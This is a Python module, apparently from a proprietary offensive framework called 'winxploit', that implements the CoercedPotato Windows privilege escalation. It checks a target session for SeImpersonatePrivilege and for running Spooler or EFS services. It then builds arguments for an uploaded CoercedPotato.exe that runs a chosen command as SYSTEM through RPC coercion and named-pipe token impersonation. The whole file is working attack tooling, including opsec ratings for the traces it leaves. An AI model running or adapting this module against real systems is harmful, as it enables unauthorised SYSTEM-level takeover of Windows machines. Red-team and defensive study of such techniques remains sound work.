"""
winxploit.modules.escalation.potato.coerced_potato - CoercedPotato
===================================================================

Implements the CoercedPotato privilege escalation technique which uses
named pipe impersonation triggered by RPC coercion methods to achieve
SYSTEM token impersonation.

**Mechanism**: CoercedPotato creates a named pipe listener and then
triggers authentication from a privileged SYSTEM service using various
RPC coercion methods (EfsRpc, SpoolSv, NetApi, etc.).  When the service
authenticates to the named pipe, the resulting token is impersonated
to execute commands as SYSTEM.

This variant leverages the same coercion techniques used in PetitPotam,
PrinterBug, and similar relay attacks, but applies them locally for
privilege escalation.

Affected OS: Windows 10 (1607+), Windows 11, Windows Server 2016-2022.

MITRE ATT&CK: T1134.001 (Access Token Manipulation: Token Impersonation)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

from typing import Any

from winxploit.core.module_base import (
    OpsecRating,
    OptionType,
    Reliability,
)
from winxploit.core.module_result import CheckResult
from winxploit.modules.escalation.potato.base import PotatoModuleBase


class CoercedPotato(PotatoModuleBase):
    """CoercedPotato privilege escalation via named pipe impersonation
    triggered by RPC authentication coercion.

    Uses multiple RPC coercion methods (EfsRpc, SpoolSv, NetApi, MS-RPRN,
    etc.) to force a SYSTEM-level service to authenticate to a controlled
    named pipe, then impersonates the captured token.  This provides wide
    compatibility as the tool tries multiple coercion methods sequentially.
    """

    # -- Module metadata ---------------------------------------------------

    name = "escalation/potato/coerced_potato"
    description = (
        "CoercedPotato -- named pipe impersonation via RPC coercion "
        "for SYSTEM escalation on modern Windows"
    )
    authors = ["@Hackvens", "Hackchive Labs"]
    references = [
        "https://github.com/hackvens/CoercedPotato",
        "https://attack.mitre.org/techniques/T1134/001/",
    ]
    mitre_attack = ["T1134.001"]
    required_privileges = ["SeImpersonatePrivilege"]
    opsec_rating = OpsecRating.LOW
    opsec_artifacts = [
        "Binary upload to target filesystem",
        "Process creation (CoercedPotato executable)",
        "Named pipe creation",
        "RPC coercion call to SYSTEM service",
    ]
    reliability = Reliability.STABLE
    affected_os = [
        "Windows 10 (1607+)",
        "Windows 11",
        "Windows Server 2016",
        "Windows Server 2019",
        "Windows Server 2022",
    ]

    variant_name = "coerced_potato"
    variant_binary = "CoercedPotato.exe"

    # -- Options -----------------------------------------------------------

    def _register_options(self) -> None:
        super()._register_options()
        self.register_option(
            name="COERCION_METHOD",
            description="RPC coercion method: auto, EfsRpc, SpoolSv, NetApi, MS-RPRN",
            option_type=OptionType.ENUM,
            required=False,
            default="auto",
            choices=["auto", "EfsRpc", "SpoolSv", "NetApi", "MS-RPRN"],
        )
        self.register_option(
            name="PIPE_NAME",
            description="Custom named pipe name",
            option_type=OptionType.STRING,
            required=False,
        )

    # -- Check -------------------------------------------------------------

    async def check(self, session: Any) -> CheckResult:
        """Verify SeImpersonatePrivilege and check for available coercion
        targets (Print Spooler, EFS, etc.)."""
        base_check = await super().check(session)
        if not base_check.vulnerable:
            return base_check

        available_methods: list[str] = []

        try:
            # Check Print Spooler
            stdout, _, _ = await self._exec(
                session, 'sc query Spooler | findstr STATE'
            )
            if stdout and "RUNNING" in stdout.upper():
                available_methods.append("SpoolSv/MS-RPRN")

            # Check EFS service
            stdout, _, _ = await self._exec(
                session, 'sc query EFS | findstr STATE'
            )
            if stdout and "RUNNING" in stdout.upper():
                available_methods.append("EfsRpc")

        except Exception:
            pass

        if available_methods:
            return CheckResult.likely_vulnerable(
                confidence=0.85,
                details=(
                    f"SeImpersonatePrivilege present.  "
                    f"Available coercion targets: {', '.join(available_methods)}"
                ),
            )

        return CheckResult.likely_vulnerable(
            confidence=0.65,
            details=(
                "SeImpersonatePrivilege present.  "
                "Could not confirm specific coercion targets; "
                "CoercedPotato will try multiple methods."
            ),
        )

    # -- Command args ------------------------------------------------------

    def _build_command_args(self) -> str:
        """Build CoercedPotato command-line arguments."""
        command = self.get_option("COMMAND")
        method = self.get_option("COERCION_METHOD")
        pipe_name = self.get_option("PIPE_NAME")

        args = [
            f'-cmd "{command}"',
        ]

        if method and method != "auto":
            args.append(f"-m {method}")

        if pipe_name:
            args.append(f'-n "{pipe_name}"')

        return " ".join(args)
